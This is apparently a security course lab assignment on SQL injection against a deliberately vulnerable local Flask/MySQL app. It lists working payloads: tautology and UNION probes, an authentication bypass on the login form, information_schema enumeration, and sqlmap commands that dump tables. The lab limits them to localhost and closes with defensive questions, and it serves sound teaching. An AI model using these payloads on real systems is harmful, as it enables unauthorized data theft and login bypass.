# Lab 5 — SQL Injection I & II: Identification and Exploitation (50 pts)

**Due:** Week 10 — see Canvas for the authoritative due date.
**Submission:** Screen recording (.wmv) + write-up via a pull request in your private student upload repo, with the PR link submitted in Canvas.

## Scenario

`Acme Storefront` is a real two-tier web app: a Flask container talking to MySQL over an isolated Docker network — exactly the architecture a real SQLi attacker faces. The code is intentionally vulnerable (`VULN_MODE=true`). Your job: **find the injections manually, then exploit them with sqlmap, and extract the flag** from `storefront.secrets`.

**Rules of engagement:** only attack `http://localhost:5000` and the `web` container on the compose network. Everything you do here is legal *because it's yours* — never run these techniques against systems you don't own or lack written authorization for.

## Part 1 — Recon & Identification (15 pts)

```bash
cd Lab5
docker compose up -d --build
curl http://localhost:5000
```

Probe `/search?q=` manually (browser or curl):

| Probe | What you're testing |
|---|---|
| `q=laptop` | baseline — normal result |
| `q='` | error-based: does a raw DB error leak back? |
| `q=' OR '1'='1` | tautology — all rows returned? |
| `q=' OR '1'='2` | boolean false — compare with previous response |
| `q=%' ORDER BY 3-- -` | column counting (walk the number until it errors) |
| `q=%' UNION SELECT 1,2-- -` | UNION probing — do injected columns render? |

Record the exact input, the response, and what it tells you for **at least three** working identification techniques. Capture the leaked MySQL error in your video — it's proof the app concatenates input into SQL.

Also probe the `/login` form: can `' OR '1'='1'-- -` as the username bypass authentication? Document what happened and why.

## Part 2 — Manual Exploitation (10 pts)

Using UNION injection on `/search`, enumerate the database **by hand**:

```sql
%' UNION SELECT schema_name,2 FROM information_schema.schemata-- -
%' UNION SELECT table_name,2 FROM information_schema.tables WHERE table_schema='storefront'-- -
%' UNION SELECT column_name,2 FROM information_schema.columns WHERE table_name='secrets'-- -
%' UNION SELECT flag,2 FROM storefront.secrets-- -
```

Show the flag value in your capture.

## Part 3 — Automated Exploitation with sqlmap (15 pts)

Run sqlmap from the tools container — it shares the compose network, so target `web` by name:

```bash
docker compose --profile tools run --rm sqlmap \
  -u "http://web:5000/search?q=test" --batch --banner --current-user --current-db

docker compose --profile tools run --rm sqlmap \
  -u "http://web:5000/search?q=test" --batch -D storefront --tables

docker compose --profile tools run --rm sqlmap \
  -u "http://web:5000/search?q=test" --batch -D storefront -T secrets --dump
```

Then attack the login form (POST data):

```bash
docker compose --profile tools run --rm sqlmap \
  -u "http://web:5000/login" --data="u=x&p=y" --batch --technique=B --level=3 --risk=2 --dump
```

Document: which techniques sqlmap detected, the DBMS fingerprint, and full dumped output.

## Part 4 — Analysis (10 pts)

1. Draw the query your injection produced for the working UNION payload (the full SQL string the server actually ran).
2. Why did the leaked error message in Part 1 shorten your identification time from "blind guessing" to "guided probing"?
3. What grants does `svc_app` have, and how did that limit what you could do? What would an attacker have gotten if the app ran as `root`?
4. The `users` table stores plaintext passwords — what defense (beyond SQLi fixes) should have protected them?

## Rubric

| Component | Points |
|---|---|
| ≥3 manual identification techniques with evidence | 15 |
| Manual UNION enumeration → flag extracted | 10 |
| sqlmap enumeration + dump (GET and POST) | 15 |
| Analysis Q1–Q4 | 10 |

## Cleanup

```bash
docker compose down -v
```
